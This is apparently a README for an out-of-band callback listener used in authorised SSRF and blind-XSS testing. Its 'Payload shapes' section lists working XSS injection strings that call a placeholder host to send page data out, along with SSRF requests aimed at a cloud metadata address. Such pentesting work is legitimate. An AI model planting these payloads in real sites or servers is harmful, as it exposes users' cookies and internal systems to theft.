# OOB listener

Out-of-band callback server for **authorised** security testing. It exists to
answer one question that no other technique can answer: did the target server
actually make the request I asked it to make?

Use it for:

- **SSRF** — point a URL parameter at this host and watch for the hit.
- **Blind XSS** — drop a payload into a form, wait for the admin's browser to
  call back.
- **Webhook and callback endpoints** that you cannot otherwise observe.
- **DNS and redirect pivots** that end in an HTTP request.

Only run this against targets you are authorised to test. A callback is proof of
reachability; it is not permission.

## Run locally

Requires Node 20 or newer.

```bash
node server.js
```

Then open `http://localhost:8080/`. Every request to any path is recorded.

```bash
PORT=9000 LISTENER_TOKEN=secret node server.js
```

| Variable | Default | Meaning |
|---|---|---|
| `PORT` | `8080` | Listen port |
| `LISTENER_TOKEN` | unset | When set, `/hits` and `/clear` require `?token=` or an `X-Listener-Token` header. Probe paths stay open so payloads still work. |
| `MAX_HITS` | `2000` | Ring-buffer size; oldest hits are dropped |

## Endpoints

| Path | Method | Purpose |
|---|---|---|
| `/` | GET | Live HTML feed, newest first |
| `/hits` | GET | JSON export of every recorded hit |
| `/clear` | POST | Empty the buffer |
| anything else | any | Recorded as a probe, answered with a 1×1 GIF |

Answering probes with a GIF matters: `<img src>` and `<script src>` payloads
resolve cleanly instead of leaving a broken element that a page might hide.

Each hit records method, full path, client IP, all headers, and the request body
up to 8 KiB. The path alone often carries the payload, so it is kept verbatim.

## Deploy so a target on the internet can reach it

The server is ordinary Node with no dependencies. Any host that runs Node or a
long-lived container works.

**Render / Railway / Fly.io** — create a service from this directory. Start
command `node server.js`. They inject `PORT`; nothing else is needed.

**A VPS**

```bash
git clone <your fork> oob-listener && cd oob-listener
PORT=8080 LISTENER_TOKEN="$(openssl rand -hex 16)" nohup node server.js > listener.log 2>&1 &
```

Put TLS in front with Caddy so payloads work on `https://` origins:

```
oob.example.com {
    reverse_proxy 127.0.0.1:8080
}
```

**Behind a tunnel while testing from a laptop**

```bash
cloudflared tunnel --url http://localhost:8080
```

The printed `https://…trycloudflare.com` URL is your callback host. This is the
fastest way to get a working listener without owning a domain.

## Payload shapes

Once you have a callback host, these are the forms that prove execution:

```html
<!-- image context, survives most sanitisers -->
<img src=x onerror="fetch('https://OOB/c?d='+encodeURIComponent(document.domain))">

<!-- attribute break-out -->
" onfocus="fetch('https://OOB/a')" autofocus x="

<!-- inside a script block -->
';fetch('https://OOB/s');//

<!-- SSRF candidate, server side -->
GET /fetch?url=http://OOB/ssrf
GET /fetch?url=http://OOB@169.254.169.254/
```

A hit proves the request reached you. To prove **impact** you still need what
came with it: the origin server's headers, a session cookie, or the content the
server fetched for you. This listener captures all three when the target sends
them.

## Reading the result

- **Hit from an internal RFC1918 address** — the server proxied through its own
  network; that is SSRF, not a public client.
- **Hit carrying `Cookie` or `Authorization`** — the request came from an
  authenticated context.
- **Hit whose `User-Agent` is a headless browser** — a render or screenshot
  service fetched your payload; check whether it also returned the body.
- **No hit after a correct payload** — the sink is not reachable, or a filter
  blocked the outbound request. Record that as tested and closed.

## License

MIT
